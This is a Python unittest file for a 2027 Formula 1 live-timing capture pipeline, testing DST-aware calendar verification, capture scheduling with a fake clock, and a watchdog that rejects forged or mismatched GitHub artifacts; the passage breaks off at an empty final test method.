"""2027 live capture: calendar verification, arming plan, capture custody and
watchdog. No provider calls, no network, no credentials."""
from __future__ import annotations

import copy
import datetime as dt
import hashlib
import io
import json
import os
from pathlib import Path
import sys
import tempfile
import urllib.error
import unittest
from unittest import mock
import zipfile

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "scripts/live_capture"))
import f1_2027_calendar_v1 as cal  # noqa: E402
import f1_2027_live_capture_v1 as cap  # noqa: E402
import f1_2027_capture_watchdog_v1 as wd  # noqa: E402

UTC = dt.timezone.utc
T = cal.parse_utc
WORKFLOWS = ROOT / ".github/workflows"


def doc():
    return json.loads(cal.DEFAULT_CALENDAR.read_text())


def records():
    return cal.sessions(doc())


class FakeClock:
    def __init__(self, start):
        self.now = start

    def __call__(self):
        return self.now

    def sleep(self, seconds):
        self.now += dt.timedelta(seconds=max(seconds, 1))


class CalendarTests(unittest.TestCase):
    def test_seed_calendar_counts_and_dst_conflict(self):
        recs = records()
        self.assertEqual(len(recs), 24)
        bad = [r for r in recs if r["status"] != "VERIFIED"]
        # RacingNews365 prints 05:00 BST (04:00Z) for Melbourne, but DST ends
        # in Melbourne at 03:00 local on 4 April 2027, so 15:00 AEST = 05:00Z.
        self.assertEqual([r["session_id"] for r in bad], ["2027_australia_race"])
        self.assertEqual(bad[0]["scheduled_start_utc"], "2027-04-04T05:00:00Z")
        self.assertIn("UTC_START_CONFLICT:RACINGNEWS365_START_TIMES_2027", bad[0]["reasons"])

    def test_known_utc_conversions(self):
        by_id = {r["session_id"]: r for r in records()}
        expected = {
            "2027_bahrain_race": "2027-03-14T15:00:00Z",
            "2027_miami_race": "2027-05-02T20:00:00Z",
            "2027_mexico_city_race": "2027-10-31T20:00:00Z",   # no DST since 2022
            "2027_las_vegas_race": "2027-11-21T04:00:00Z",     # Saturday-night race
            "2027_abu_dhabi_race": "2027-12-12T13:00:00Z",
        }
        for sid, start in expected.items():
            self.assertEqual(by_id[sid]["scheduled_start_utc"], start)
            self.assertEqual(by_id[sid]["status"], "VERIFIED")

    def test_race_window_bounds(self):
        r = cal.find(records(), "2027_bahrain_race")
        self.assertEqual(r["window_start_utc"], "2027-03-14T14:45:00Z")
        self.assertEqual(r["window_end_utc"], "2027-03-14T18:30:00Z")

    def test_single_source_is_unverified(self):
        d = doc()
        d["events"][0]["sessions"][0]["attestations"] = d["events"][0]["sessions"][0]["attestations"][:1]
        r = cal.sessions(d)[0]
        self.assertEqual(r["status"], "UNVERIFIED")
        self.assertIn("FEWER_THAN_TWO_SOURCES", r["reasons"])

    def test_press_only_is_unverified(self):
        d = doc()
        atts = d["events"][0]["sessions"][0]["attestations"]
        d["events"][0]["sessions"][0]["attestations"] = [a for a in atts if "OFFICIAL" not in a["source"]]
        r = cal.find(cal.sessions(d), "2027_bahrain_race")
        self.assertIn("NO_OFFICIAL_SOURCE", r["reasons"])

    def test_duplicate_and_unknown_sources_do_not_count(self):
        d = doc()
        s = d["events"][0]["sessions"][0]
        s["attestations"] = [s["attestations"][0], dict(s["attestations"][0]),
                             {"source": "MADE_UP", "local_start": s["local_start"]}]
        r = cal.find(cal.sessions(d), "2027_bahrain_race")
        self.assertEqual(r["status"], "UNVERIFIED")
        self.assertTrue({"DUPLICATE_SOURCE", "UNKNOWN_SOURCE", "FEWER_THAN_TWO_SOURCES"} <= set(r["reasons"]))

    def test_local_time_conflict(self):
        d = doc()
        d["events"][0]["sessions"][0]["attestations"][1]["local_start"] = "2027-03-14T19:00"
        r = cal.find(cal.sessions(d), "2027_bahrain_race")
        self.assertIn("LOCAL_START_CONFLICT:MOTORSPORT_COM_START_TIMES_2027", r["reasons"])

    def test_malformed_calendars_raise(self):
        for mutate in (
            lambda d: d.update(schema="other"),
            lambda d: d["events"][0].update(timezone="Mars/Olympus"),
            lambda d: d["events"][0]["sessions"][0].update(session_type="warmup"),
            lambda d: d["events"][0]["sessions"][0].update(local_start="2027-03-14 18:00:00"),
            lambda d: d["events"].append(copy.deepcopy(d["events"][0])),
            # Wrong day for Saudi Arabia collides with Bahrain's window.
            lambda d: d["events"][1]["sessions"][0].update(local_start="2027-03-14T19:00"),
        ):
            d = doc()
            mutate(d)
            with self.assertRaises(cal.CalendarError):
                cal.sessions(d)

    def test_nonexistent_dst_wall_time_rejected(self):
        with self.assertRaises(cal.CalendarError):
            cal.local_to_utc("2027-03-28T01:30", "Europe/London")
        with self.assertRaises(cal.CalendarError):
            cal.local_to_utc("2027-10-31T01:30", "Europe/London")  # ambiguous

    def test_naive_clock_rejected(self):
        with self.assertRaises(ValueError):
            cal.plan(records(), dt.datetime(2027, 3, 14))


class PlanTests(unittest.TestCase):
    def test_dormant_when_nothing_within_four_days(self):
        self.assertEqual(cal.plan(records(), T("2027-03-01T00:00:00Z"))["action"], "dormant")

    def test_rearm_when_beyond_horizon(self):
        p = cal.plan(records(), T("2027-03-13T00:00:00Z"))
        self.assertEqual(p["action"], "rearm")
        self.assertEqual(p["at_utc"], "2027-03-13T05:20:00Z")
        self.assertEqual(p["cursor"], "")

    def test_capture_then_watchdog_then_next_event(self):
        recs = records()
        p1 = cal.plan(recs, T("2027-03-14T12:00:00Z"))
        self.assertEqual((p1["action"], p1["session_id"], p1["at_utc"]),
                         ("capture", "2027_bahrain_race", "2027-03-14T14:35:00Z"))
        p2 = cal.plan(recs, T("2027-03-14T14:36:00Z"), p1["cursor"])
        self.assertEqual((p2["action"], p2["at_utc"]), ("watchdog", "2027-03-14T19:00:00Z"))
        # Saudi Arabia is a week away: the chain sleeps and the backstop
        # re-arms it once the next action is within four days.
        # Terminal Drive-copy check 120 min after the window (Matt 2026-12-17).
        p3 = cal.plan(recs, T("2027-03-14T19:01:00Z"), p2["cursor"])
        self.assertEqual((p3["action"], p3["session_id"], p3["at_utc"]),
                         ("custody_check", "2027_bahrain_race", "2027-03-14T20:30:00Z"))
        p3 = cal.plan(recs, T("2027-03-14T20:31:00Z"), p3["cursor"])
        self.assertEqual(p3["action"], "dormant")
        p4 = cal.plan(recs, T("2027-03-18T00:00:00Z"))
        self.assertEqual(p4["action"], "rearm")
        self.assertEqual(p4["next_action_utc"], "2027-03-21T17:35:00Z")

    def test_cursor_prevents_repeat(self):
        recs = records()
        p1 = cal.plan(recs, T("2027-03-14T14:35:00Z"))
        again = cal.plan(recs, T("2027-03-14T14:35:30Z"), p1["cursor"])
        self.assertNotEqual(again.get("session_id") and again["action"], "capture")

    def test_late_chain_still_captures_inside_window(self):
        p = cal.plan(records(), T("2027-03-14T16:00:00Z"))
        self.assertEqual(p["action"], "capture")
        self.assertTrue(p["late"])
        self.assertEqual(p["at_utc"], "2027-03-14T16:00:00Z")

    def test_late_chain_skips_closed_capture_but_runs_watchdog(self):
        p = cal.plan(records(), T("2027-03-14T20:00:00Z"))
        self.assertEqual((p["action"], p["session_id"]), ("watchdog", "2027_bahrain_race"))

    def test_unverified_session_never_armed(self):
        recs = records()
        t = T("2027-04-04T00:00:00Z")
        p = cal.plan(recs, t)
        self.assertNotEqual(p.get("session_id"), "2027_australia_race")
        h = cal.health(recs, T("2027-03-25T00:00:00Z"))
        self.assertEqual(h["status"], "FAIL_UNVERIFIED_SESSION_SOON")
        self.assertEqual(cal.health(recs, T("2027-03-01T00:00:00Z"))["status"], "OK")

    def test_restart_cursor_skips_stale_but_keeps_open_window(self):
        recs = records()
        # Chain died mid-race; backstop restarts it 1 h into the window.
        now = T("2027-03-14T16:00:00Z")
        p = cal.plan(recs, now, cal.restart_cursor(now))
        self.assertEqual((p["action"], p["session_id"]), ("capture", "2027_bahrain_race"))
        # Restarted the next morning: the old watchdog is not repeated.
        now = T("2027-03-15T06:00:00Z")
        self.assertEqual(cal.plan(recs, now, cal.restart_cursor(now))["action"], "dormant")

    def test_unadvanced_cursor_retries_same_action(self):
        recs = records()
        first = cal.plan(recs, T("2027-03-14T14:35:00Z"))
        # Dispatch failed; successor runs 7 min later with the OLD cursor ("").
        retry = cal.plan(recs, T("2027-03-14T14:42:00Z"), "")
        self.assertEqual((retry["action"], retry["session_id"], retry["cursor"]),
                         ("capture", first["session_id"], first["cursor"]))
        self.assertTrue(retry["late"])
        # Retrying stops once the window has closed: the watchdog is next.
        expired = cal.plan(recs, T("2027-03-14T18:31:00Z"), "")
        self.assertEqual(expired["action"], "watchdog")

    def test_bad_cursor_rejected(self):
        with self.assertRaises(ValueError):
            cal.plan(records(), T("2027-03-14T12:00:00Z"), "garbage")

    def test_full_season_chain_simulation_never_misses(self):
        """Walk a chain through the season; every verified session gets one
        capture before its window and one watchdog after, none repeated."""
        recs = records()
        now, cursor, seen = T("2027-03-10T12:00:00Z"), "", []
        for _ in range(2000):
            p = cal.plan(recs, now, cursor)
            if p["action"] == "dormant":
                # Backstop cron fires late (up to 10 h) and restarts the chain
                # with an empty cursor.
                now += dt.timedelta(hours=10)
                cursor = cal.restart_cursor(now)
                if now > T("2027-12-31T00:00:00Z"):
                    break
                continue
            now = max(now, T(p["at_utc"])) + dt.timedelta(minutes=1)
            if p["action"] in {"capture", "watchdog", "custody_check"}:
                seen.append((p["action"], p["session_id"], p["at_utc"]))
            cursor = p["cursor"]
        verified = [r for r in recs if r["status"] == "VERIFIED"]
        caps = [s for s in seen if s[0] == "capture"]
        self.assertEqual(len(caps), len(verified))
        self.assertEqual(len(set(caps)), len(caps))
        for _, sid, at in caps:
            self.assertLess(T(at), T(cal.find(recs, sid)["window_start_utc"]))
        self.assertEqual(sum(s[0] == "watchdog" for s in seen), len(verified))
        self.assertEqual(sum(s[0] == "custody_check" for s in seen), len(verified))
        for _, sid, at in (x for x in seen if x[0] == "custody_check"):
            self.assertEqual(T(at), T(cal.find(recs, sid)["window_end_utc"]) + dt.timedelta(minutes=120))


def fake_child_factory(clock, *, lines=3, exit_early=False, write=True):
    class Child:
        def __init__(self, raw):
            self.raw, self.returncode, self.n = raw, None, 0
            raw.write_text("", encoding="utf-8")

        def poll(self):
            if write and self.n < lines:
                stamp = clock().strftime("%Y-%m-%dT%H:%M:%S.000Z")
                with self.raw.open("a") as out:
                    out.write(f"['TimingData', {{'Lines': {{}}}}, '{stamp}']\n")
                self.n += 1
            if exit_early and self.n >= lines:
                self.returncode = 1
            return self.returncode

        def terminate(self):
            self.returncode = -15

        def kill(self):
            self.returncode = -9

        def wait(self, timeout=None):
            return self.returncode
    return Child


class CaptureTests(unittest.TestCase):
    def run_capture(self, at, *, factory_kw=None, env=None, sid="2027_bahrain_race"):
        clock = FakeClock(T(at))
        d = tempfile.mkdtemp()
        env = {"F1_USERNAME": "u", "F1_PASSWORD": "p"} if env is None else env
        with mock.patch.dict(os.environ, env, clear=True):
            m, code = cap.capture(d, sid, replica="a", clock=clock, sleep=clock.sleep,
                                  child_factory=fake_child_factory(clock, **(factory_kw or {})),
                                  poll_seconds=600)
        return m, code, Path(d)

    def test_full_window_capture_keeps_clocks_distinct(self):
        m, code, d = self.run_capture("2027-03-14T14:35:00Z")
        self.assertEqual((m["result"], code), ("CAPTURED_ORIGINAL_BYTES", 0))
        raw = (d / cap.PACKETS).read_bytes()
        self.assertEqual(m["original_packet_bytes"], len(raw))
        self.assertEqual(m["original_packet_sha256"], hashlib.sha256(raw).hexdigest())
        self.assertIsNone(m["event_time_utc"])
        self.assertEqual(m["event_time_status"], "NOT_DERIVED_AT_CAPTURE")
        self.assertEqual(m["recording_started_utc"], "2027-03-14T14:45:00Z")
        self.assertEqual(m["first_observed_utc"], "2027-03-14T14:45:00Z")
        self.assertTrue(m["publisher_time_first_utc"].startswith("2027-03-14T14:45"))
        self.assertGreaterEqual(T(m["ingested_utc"]), T(m["first_observed_utc"]))
        self.assertGreaterEqual(T(m["recording_finished_utc"]), T("2027-03-14T18:30:00Z"))
        self.assertEqual(m["topic_counts"], {"TimingData": 3})
        self.assertTrue((d / cap.CHECKPOINTS).read_text().startswith("observed_utc,byte_offset"))
        for flag in wd.FALSE_FLAGS:
            self.assertIs(m[flag], False)

    def test_complete_window_is_labelled(self):
        m, code, _ = self.run_capture("2027-03-14T14:35:00Z")
        self.assertEqual(m["window_coverage"], "COMPLETE_WINDOW")

    def test_late_start_is_partial_not_complete(self):
        # Chain started late: inside the window, 30 min after it opened.
        m, code, _ = self.run_capture("2027-03-14T15:15:00Z")
        self.assertEqual((m["result"], code), ("CAPTURED_ORIGINAL_BYTES_PARTIAL", 2))
        self.assertEqual(m["window_coverage"], "PARTIAL_WINDOW")
        self.assertIn("RECORDING_STARTED_LATE", m["reason_codes"])

    def test_start_within_tolerance_is_complete(self):
        m, code, _ = self.run_capture("2027-03-14T14:46:30Z")
        self.assertEqual((m["result"], code), ("CAPTURED_ORIGINAL_BYTES", 0))

    def test_zero_bytes_in_window_fails(self):
        m, code, _ = self.run_capture("2027-03-14T14:35:00Z", factory_kw={"write": False})
        self.assertEqual((m["result"], code), ("FAIL_NO_ORIGINAL_BYTES", 2))

    def test_recorder_exiting_early_is_partial_and_loud(self):
        m, code, _ = self.run_capture("2027-03-14T14:35:00Z", factory_kw={"exit_early": True, "lines": 1})
        self.assertEqual((m["result"], code), ("CAPTURED_ORIGINAL_BYTES_PARTIAL", 2))
        self.assertEqual(m["window_coverage"], "PARTIAL_WINDOW")
        self.assertIn("RECORDER_EXITED_BEFORE_WINDOW_END", m["reason_codes"])

    def test_missing_credentials_fail_before_recording(self):
        m, code, d = self.run_capture("2027-03-14T14:35:00Z", env={})
        self.assertEqual((m["result"], code), ("FAIL_AUTH_NOT_CONFIGURED", 2))
        self.assertFalse((d / cap.PACKETS).exists())

    def test_too_early_and_closed_window(self):
        m, code, _ = self.run_capture("2027-03-14T10:00:00Z")
        self.assertEqual(m["result"], "HOLD_TOO_EARLY")
        self.assertNotEqual(code, 0)
        m, code, _ = self.run_capture("2027-03-14T18:30:00Z")
        self.assertEqual((m["result"], code), ("HOLD_WINDOW_ALREADY_CLOSED", 0))

    def test_unverified_session_never_records(self):
        m, code, d = self.run_capture("2027-04-04T04:40:00Z", sid="2027_australia_race")
        self.assertEqual(m["result"], "HOLD_SESSION_NOT_VERIFIED")
        self.assertNotEqual(code, 0)
        self.assertFalse((d / cap.PACKETS).exists())

    def test_unknown_session_and_replica(self):
        with self.assertRaises(ValueError):
            self.run_capture("2027-03-14T14:35:00Z", sid="2027_nowhere_race")
        with self.assertRaises(ValueError):
            cap.capture(tempfile.mkdtemp(), "2027_bahrain_race", replica="z")

    def test_drill_uses_no_credentials_and_synthetic_bytes(self):
        anchor = "2027-01-10T10:00:00Z"
        sid = cal.drill_calendar(T(anchor))[0]["session_id"]
        clock = FakeClock(T("2027-01-10T10:05:00Z"))
        d = tempfile.mkdtemp()
        with mock.patch.dict(os.environ, {}, clear=True), \
                mock.patch.object(cap, "signalr_child", side_effect=AssertionError("provider")):
            m, code = cap.capture(d, sid, replica="a", drill_anchor=anchor,
                                  clock=clock, sleep=clock.sleep, poll_seconds=60)
        self.assertEqual((m["result"], code), ("CAPTURED_ORIGINAL_BYTES", 0))
        self.assertTrue(m["drill"])
        self.assertIn("DRILL_SYNTHETIC_NOT_F1", (Path(d) / cap.PACKETS).read_text())

    def test_publisher_timestamp_scan_ignores_garbage(self):
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "raw.txt"
            p.write_text("['A', {}, '2027-03-14T15:00:01.5Z']\nnot a packet\n\n"
                         "['B', {}, '2027-13-99T99:99:99Z']\n", encoding="utf-8")
            s = cap.scan_packets(p)
        self.assertEqual(s["packet_lines"], 3)
        self.assertEqual(s["publisher_time_parsed_lines"], 1)
        self.assertEqual(s["topic_counts"], {"A": 1, "unknown": 1, "B": 1})


def make_zip(manifest, raw, checkpoints=None):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr(cap.MANIFEST, json.dumps(manifest))
        z.writestr(cap.PACKETS, raw)
        if checkpoints is not None:
            z.writestr(cap.CHECKPOINTS, checkpoints)
    return buf.getvalue()


RUN_ENV = {"F1_USERNAME": "u", "F1_PASSWORD": "p", "GITHUB_RUN_ID": "11",
           "GITHUB_RUN_ATTEMPT": "1", "GITHUB_SHA": "abc1230000000000000000000000000000000000"}
CALENDAR_BYTES = cal.DEFAULT_CALENDAR.read_bytes()


def run_entry(run_id=11, **over):
    run = {"id": run_id, "status": "completed", "head_sha": "abc1230000000000000000000000000000000000", "run_attempt": 1,
           "head_branch": "main",
           "path": ".github/workflows/f1-2027-live-capture.yml",
           "event": "workflow_dispatch",
           "repository": {"full_name": wd.REPO}}
    run.update(over)
    return run


def digest(b):
    return "sha256:" + hashlib.sha256(b).hexdigest()


class WatchdogTests(unittest.TestCase):
    def capture(self, at="2027-03-14T14:35:00Z", **kw):
        clock = FakeClock(T(at))
        d = Path(tempfile.mkdtemp())
        with mock.patch.dict(os.environ, RUN_ENV, clear=True):
            manifest, _ = cap.capture(d, "2027_bahrain_race", replica="a",
                                      clock=clock, sleep=clock.sleep,
                                      child_factory=fake_child_factory(clock, **kw),
                                      poll_seconds=600)
        return manifest, (d / cap.PACKETS).read_bytes(), (d / cap.CHECKPOINTS).read_text()

    def setUp(self):
        self.manifest, self.raw, self.cps = self.capture()
        self.record = cal.find(records(), "2027_bahrain_race")
        self.name_a = "f1-2027-capture-2027_bahrain_race-a-11-1"
        self.zip_a = make_zip(self.manifest, self.raw, self.cps)

    def fetcher(self, artifacts, runs=None, attempts=None, calendar=CALENDAR_BYTES):
        """artifacts: [(name, zip_bytes)] or [(name, zip_bytes, catalog_digest)]."""
        runs = runs if runs is not None else [run_entry(), run_entry(12, status="in_progress")]
        arts = [(a[0], a[1], a[2] if len(a) > 2 else digest(a[1])) for a in artifacts]
        by_id = {r["id"]: r for r in runs}

        def fetch(path, **_):
            page = int(path.rsplit("page=", 1)[1]) if "page=" in path else 1
            if path.startswith("actions/workflows/"):
                return json.dumps({"workflow_runs": runs[(page - 1) * 100:page * 100]}).encode()
            if path.startswith("contents/"):
                import base64
                return json.dumps({"encoding": "base64",
                                   "content": base64.b64encode(calendar).decode()}).encode()
            if "/attempts/" in path:
                run_id, n = int(path.split("/")[2]), int(path.split("/")[4])
                ev = (attempts or {}).get((run_id, n))
                if ev is None:
                    ev = {"id": run_id, "run_attempt": n, "head_sha": by_id[run_id]["head_sha"],
                          "path": ".github/workflows/f1-2027-live-capture.yml", "status": "completed"}
                elif ev == "NULL":
                    ev = None
                return json.dumps(ev).encode()
            if path.startswith("actions/runs/"):
                run_id = int(path.split("/")[2])
                mine = [{"id": i, "name": n, "expired": False, "digest": dg}
                        for i, (n, _, dg) in enumerate(arts) if n.split("-")[-2] == str(run_id)]
                return json.dumps({"artifacts": mine if page == 1 else []}).encode()
            if path.startswith("actions/artifacts/"):
                return arts[int(path.split("/")[2])][1]
            raise AssertionError("unexpected path " + path)
        return fetch

    def assess(self, artifacts, at="2027-03-14T19:00:00Z", **kw):
        return wd.assess(self.record, T(at), fetch=self.fetcher(artifacts, **kw))

    def test_complete_single_and_double_replica(self):
        r = self.assess([(self.name_a, self.zip_a)])
        self.assertEqual(r["status"], "OK_COMPLETE_SINGLE_REPLICA")
        self.assertEqual(r["verified"][0]["provider_completeness"], "NOT_ESTABLISHED")
        b = dict(self.manifest, replica="b", github_run_id="13")
        art = [(self.name_a, self.zip_a),
               ("f1-2027-capture-2027_bahrain_race-b-13-1", make_zip(b, self.raw, self.cps))]
        r = self.assess(art, runs=[run_entry(), run_entry(13)])
        self.assertEqual(r["status"], "OK_COMPLETE_WINDOW_RETAINED")
        self.assertEqual(r["independent_chains_complete"], ["a", "b"])

    def test_manual_replica_is_not_independent_redundancy(self):
        m = dict(self.manifest, replica="manual", github_run_id="13")
        art = [(self.name_a, self.zip_a),
               ("f1-2027-capture-2027_bahrain_race-manual-13-1", make_zip(m, self.raw, self.cps))]
        r = self.assess(art, runs=[run_entry(), run_entry(13)])
        self.assertEqual(r["status"], "OK_COMPLETE_SINGLE_REPLICA")

    def test_partial_only_is_not_green(self):
        m, raw, cps = self.capture(exit_early=True, lines=1)
        r = self.assess([(self.name_a, make_zip(m, raw, cps))])
        self.assertEqual(r["status"], "PARTIAL_ORIGINAL_BYTES_RETAINED")
        m, raw, cps = self.capture(at="2027-03-14T15:15:00Z")
        r = self.assess([(self.name_a, make_zip(m, raw, cps))])
        self.assertEqual(r["status"], "PARTIAL_ORIGINAL_BYTES_RETAINED")

    def test_partial_watchdog_exit_is_nonzero(self):
        with tempfile.TemporaryDirectory() as d, \
                mock.patch.object(wd, "assess", return_value={"status": "PARTIAL_ORIGINAL_BYTES_RETAINED"}), \
                mock.patch.dict(os.environ, {}, clear=True):
            code = wd.main(["watchdog", "--session-id", "2027_bahrain_race",
                            "--report", str(Path(d) / "r.json")])
        self.assertEqual(code, 2)

    def test_codex_reproduction_self_labelled_complete_rejected(self):
        """Codex's offline counterexample (2026-12-17 02:24Z): one hashed
        line, first observation 30 min into the window, finished 1 min later,
        not timeboxed, wrong event and calendar digest, attempt 99 — with
        both labels claiming complete. Each defect alone must be rejected."""
        raw = b"['TimingData', {}, '2027-03-14T15:15:00.000Z']\n"
        base = dict(self.manifest, original_packet_bytes=len(raw),
                    original_packet_sha256=hashlib.sha256(raw).hexdigest(), packet_lines=1,
                    recording_started_utc="2027-03-14T15:15:00Z",
                    first_observed_utc="2027-03-14T15:15:00Z",
                    last_observed_utc="2027-03-14T15:15:00Z",
                    recording_finished_utc="2027-03-14T15:16:00Z",
                    ingested_utc="2027-03-14T15:16:00Z", recorder_timeboxed=False)
        cps = f"observed_utc,byte_offset\n2027-03-14T15:15:00Z,{len(raw)}\n"
        r = self.assess([(self.name_a, make_zip(base, raw, cps))])
        self.assertEqual(r["rejected"][0]["reason"], "COMPLETE_LABEL_CONTRADICTED_BY_EVIDENCE")
        for over, reason in (({"event_id": "2027_miami"}, "EVENT_MISMATCH"),
                             ({"calendar_sha256": "0" * 64}, "CALENDAR_DIGEST_MISMATCH"),
                             ({"github_run_attempt": "99"}, "RUN_IDENTITY_MISMATCH")):
            r = self.assess([(self.name_a, make_zip(dict(base, **over), raw, cps))])
            self.assertEqual(r["rejected"][0]["reason"], reason, over)
        # Name and manifest agree on attempt 99 but the run has had only 1.
        m99 = dict(self.manifest, github_run_attempt="99")
        r = self.assess([("f1-2027-capture-2027_bahrain_race-a-11-99",
                          make_zip(m99, self.raw, self.cps))])
        self.assertEqual(r["rejected"][0]["reason"], "ATTEMPT_OUT_OF_RANGE")
        self.assertEqual(r["status"], "FAIL_MISSED_CAPTURE_WINDOW")

    def test_paired_label_tampering_on_partial_rejected(self):
        m, raw, cps = self.capture(exit_early=True, lines=1)
        forged = dict(m, result="CAPTURED_ORIGINAL_BYTES", window_coverage="COMPLETE_WINDOW")
        r = self.assess([(self.name_a, make_zip(forged, raw, cps))])
        self.assertEqual(r["rejected"][0]["reason"], "COMPLETE_LABEL_CONTRADICTED_BY_EVIDENCE")
        forged = dict(m, result="CAPTURED_ORIGINAL_BYTES", window_coverage="COMPLETE_WINDOW",
                      recorder_timeboxed=True)
        r = self.assess([(self.name_a, make_zip(forged, raw, cps))])
        self.assertEqual(r["rejected"][0]["reason"], "COMPLETE_LABEL_CONTRADICTED_BY_EVIDENCE")

    def test_checkpoint_evidence_required_and_checked(self):
        cases = {
            "CHECKPOINTS_MISSING": None,
            "CHECKPOINTS_MALFORMED": "observed,offset\n",
            "CHECKPOINTS_NOT_ORDERED": "observed_utc,byte_offset\n2027-03-14T14:45:00Z,50\n2027-03-14T14:55:00Z,10\n",
            "CHECKPOINT_FINAL_OFFSET_MISMATCH": "observed_utc,byte_offset\n2027-03-14T14:45:00Z,1\n",
        }
        for reason, cps in cases.items():
            with self.subTest(reason=reason):
                r = self.assess([(self.name_a, make_zip(self.manifest, self.raw, cps))])
                self.assertEqual(r["rejected"][0]["reason"], reason)
        moved = dict(self.manifest, first_observed_utc="2027-03-14T14:46:00Z")
        r = self.assess([(self.name_a, make_zip(moved, self.raw, self.cps))])
        self.assertEqual(r["rejected"][0]["reason"], "CHECKPOINT_CLOCK_MISMATCH")

    def test_wrong_catalog_digest_rejected(self):
        r = self.assess([(self.name_a, self.zip_a, "sha256:" + "0" * 64)])
        self.assertEqual(r["rejected"][0]["reason"], "ARTIFACT_DIGEST_MISMATCH")

    def test_attempt_evidence_must_match(self):
        good = {"id": 11, "run_attempt": 1, "head_sha": "abc1230000000000000000000000000000000000",
                "path": ".github/workflows/f1-2027-live-capture.yml", "status": "completed"}
        for over in ({"head_sha": "zzz"}, {"id": 99}, {"run_attempt": 2},
                     {"path": ".github/workflows/other.yml"}, {"status": "in_progress"}):
            with self.subTest(over=over):
                r = self.assess([(self.name_a, self.zip_a)], attempts={(11, 1): dict(good, **over)})
                self.assertEqual(r["rejected"][0]["reason"], "ATTEMPT_EVIDENCE_MISMATCH")
        r = self.assess([(self.name_a, self.zip_a)], attempts={(11, 1): good})
        self.assertEqual(r["status"], "OK_COMPLETE_SINGLE_REPLICA")   # valid control

    def test_codex_a1r_missing_external_evidence_fails_closed(self):
        """Codex delta review 2026-12-17 07:27Z (A1-R): an omitted catalog
        digest or a JSON-null attempt response was accepted as green."""
        for dg in (None, "", "sha256:XYZ", "md5:" + "0" * 32, 5):
            with self.subTest(digest=dg):
                r = self.assess([(self.name_a, self.zip_a, dg)])
                self.assertEqual(r["rejected"][0]["reason"], "ARTIFACT_DIGEST_MISSING_OR_MALFORMED")
                self.assertEqual(r["status"], "FAIL_CUSTODY_EVIDENCE_UNAVAILABLE")
        for ev in ("NULL", [], "text"):
            with self.subTest(attempt=ev):
                r = self.assess([(self.name_a, self.zip_a)], attempts={(11, 1): ev})
                self.assertEqual(r["rejected"][0]["reason"], "ATTEMPT_EVIDENCE_MISSING")
                self.assertEqual(r["status"], "FAIL_CUSTODY_EVIDENCE_UNAVAILABLE")
        # Direct calls on the run-bound path also fail closed.
        run, ident = run_entry(), {"replica": "a", "run_id": 11, "attempt": 1}
        ok, reason, _, _ = wd.verify_artifact(self.zip_a, self.record, run, ident)
        self.assertEqual((ok, reason), (False, "ARTIFACT_DIGEST_MISSING_OR_MALFORMED"))
        ok, reason, _, _ = wd.verify_artifact(self.zip_a, self.record, run, None)
        self.assertEqual((ok, reason), (False, "RUN_EVIDENCE_MISSING"))

    def test_calendar_revised_since_capture_rejected(self):
        r = self.assess([(self.name_a, self.zip_a)], calendar=CALENDAR_BYTES + b" ")
        self.assertEqual(r["rejected"][0]["reason"], "CALENDAR_DIGEST_MISMATCH")

    def test_incoherent_clocks_rejected(self):
        m = dict(self.manifest, ingested_utc="2027-03-14T14:00:00Z")
        r = self.assess([(self.name_a, make_zip(m, self.raw, self.cps))])
        self.assertEqual(r["rejected"][0]["reason"], "CLOCKS_INCOHERENT")

    def test_no_artifact_is_missed_window(self):
        self.assertEqual(self.assess([])["status"], "FAIL_MISSED_CAPTURE_WINDOW")

    def test_watchdog_waits_for_window_close(self):
        self.assertEqual(self.assess([], at="2027-03-14T18:00:00Z")["status"], "HOLD_WINDOW_NOT_CLOSED")

    def test_forged_or_damaged_artifacts_rejected(self):
        m = self.manifest
        cases = {
            "SHA256_MISMATCH": (dict(m), self.raw[:-1] + b"X"),
            "BYTE_COUNT_MISMATCH": (dict(m), self.raw + b"\n"),
            "SESSION_MISMATCH": (dict(m, session_id="2027_miami_race"), self.raw),
            "WINDOW_MISMATCH": (dict(m, window_end_utc="2027-03-14T23:00:00Z"), self.raw),
            "RESULT_NOT_CAPTURED": (dict(m, result="FAIL_NO_ORIGINAL_BYTES"), self.raw),
            "AUTHORITY_FLAG_SET": (dict(m, forecast_eligible=True), self.raw),
            "FIRST_OBSERVED_OUTSIDE_WINDOW": (dict(m, first_observed_utc="2027-03-14T14:40:00Z",
                                                   recording_started_utc="2027-03-14T14:40:00Z"), self.raw),
            "EVENT_TIME_CLAIMED_AT_CAPTURE": (dict(m, event_time_utc="2027-03-14T15:00:00Z"), self.raw),
            "DRILL_FLAG_MISMATCH": (dict(m, drill=True), self.raw),
            "SCHEMA": (dict(m, schema="qatar-2026-original-live-packet-custody-v1"), self.raw),
            "RUN_IDENTITY_MISMATCH": (dict(m, github_run_id="99"), self.raw),
            "COMMIT_MISMATCH": (dict(m, github_sha="fff"), self.raw),
            "COVERAGE_LABEL_INCONSISTENT": (dict(m, window_coverage="PARTIAL_WINDOW"), self.raw),
        }
        for reason, (manifest, raw) in cases.items():
            with self.subTest(reason=reason):
                r = self.assess([(self.name_a, make_zip(manifest, raw, self.cps))])
                self.assertEqual(r["status"], "FAIL_MISSED_CAPTURE_WINDOW")
                self.assertEqual(r["rejected"][0]["reason"], reason)
        r = self.assess([(self.name_a, b"not a zip")])
        self.assertEqual(r["rejected"][0]["reason"], "ARTIFACT_UNREADABLE")

    def test_replica_or_attempt_relabelled_in_name_rejected(self):
        r = self.assess([("f1-2027-capture-2027_bahrain_race-b-11-1", self.zip_a)])
        self.assertEqual(r["rejected"][0]["reason"], "RUN_IDENTITY_MISMATCH")
        r = self.assess([("f1-2027-capture-2027_bahrain_race-a-11-2", self.zip_a)],
                        runs=[run_entry(run_attempt=2)])
        self.assertEqual(r["rejected"][0]["reason"], "RUN_IDENTITY_MISMATCH")

    def test_artifact_from_another_workflow_rejected(self):
        art = [(self.name_a, self.zip_a)]
        for over in ({"path": ".github/workflows/f1_autopilot_patch_receiver.yml"},
                     {"event": "push"}, {"repository": {"full_name": "someone/fork"}}):
            with self.subTest(over=over):
                r = self.assess(art, runs=[run_entry(**over)])
                self.assertEqual(r["rejected"][0]["reason"], "RUN_NOT_CAPTURE_WORKFLOW")
        r = self.assess(art, runs=[run_entry(head_sha="other")])
        self.assertEqual(r["rejected"][0]["reason"], "COMMIT_MISMATCH")

    def test_malformed_artifact_names_ignored(self):
